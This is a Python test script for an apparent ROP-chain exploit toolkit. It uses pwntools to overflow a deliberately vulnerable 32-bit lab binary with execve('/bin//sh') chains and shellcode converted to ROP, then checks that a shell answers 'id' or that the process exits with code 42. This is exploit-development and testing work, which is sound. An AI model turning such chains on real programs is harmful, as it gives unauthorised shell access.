"""
M2/M4 full-pipeline generalization test: builds AND runs execve and
exit(42) exploits against vuln_nested_static, a second statically linked
32-bit target (not vuln3-32), to prove the whole tool chain generalizes,
not just that chain-building avoids raising ChainError.

vuln_nested_static: offset = 32 (confirmed via offset_finder.py against
this binary directly). DATA_ADDR = 0x080da060 (confirmed via objdump;
same address as vuln3-32's .data section, since both are static,
non-PIE 32-bit binaries built with the same toolchain, landing at the
same default base address with near-identical section layout; 3872
bytes free there per objdump).

Does not modify any existing source file.
"""
import os
import random
import shutil
import tempfile
from pwn import process

from execve_chain import build_execve_chain
from shellcode_to_rop import shellcode_to_rop
from shellcode_demo import build_shellcode, DATA
from exit_demo import build_exit_shellcode, EXIT_CODE_WORD

SCRIPT_DIR = os.path.dirname(os.path.abspath(__file__))
BINARY = os.path.abspath(os.path.join(
    SCRIPT_DIR, '..', 'targets', 'offset_finder_tests', 'vuln_nested_static'))

OFFSET = 32
COMMAND = '/bin//sh'
DATA_ADDR = 0x080da060


def run_payload(chain, expect_shell):
    payload = b'A' * OFFSET + chain
    original_cwd = os.getcwd()
    scratch_dir = tempfile.mkdtemp(dir=os.path.expanduser('~'))
    try:
        local_binary = os.path.join(scratch_dir, os.path.basename(BINARY))
        shutil.copy(BINARY, local_binary)
        os.chmod(local_binary, 0o755)
        payload_file = os.path.join(scratch_dir, 'payload')
        with open(payload_file, 'wb') as f:
            f.write(payload)

        os.chdir(scratch_dir)
        p = process([local_binary, 'payload'])
        if expect_shell:
            p.sendline(b'id')
            try:
                out = p.recvrepeat(timeout=2)
            except EOFError:
                out = b''
            p.close()
            return b'uid=' in out
        else:
            p.wait()
            code = p.poll()
            p.close()
            return code == 42
    finally:
        os.chdir(original_cwd)
        shutil.rmtree(scratch_dir, ignore_errors=True)


def main():
    print(f'=== vuln_nested_static (offset={OFFSET}, DATA_ADDR={hex(DATA_ADDR)}) ===\n')

    print('M2 execve chain:')
    chain = build_execve_chain(BINARY, COMMAND, DATA_ADDR, rng=random.Random(0))
    ok = run_payload(chain, expect_shell=True)
    print(f'  shell spawned and responded to "id": {ok}\n')

    print('M4 execve shellcode:')
    sc = build_shellcode(DATA)
    chain = shellcode_to_rop(BINARY, sc, rng=random.Random(0))
    ok = run_payload(chain, expect_shell=True)
    print(f'  shell spawned and responded to "id": {ok}\n')

    print('M4 exit(42) shellcode:')
    sc = build_exit_shellcode(EXIT_CODE_WORD)
    chain = shellcode_to_rop(BINARY, sc, rng=random.Random(0))
    ok = run_payload(chain, expect_shell=False)
    print(f'  process exited with code 42: {ok}\n')


if __name__ == '__main__':
    main()

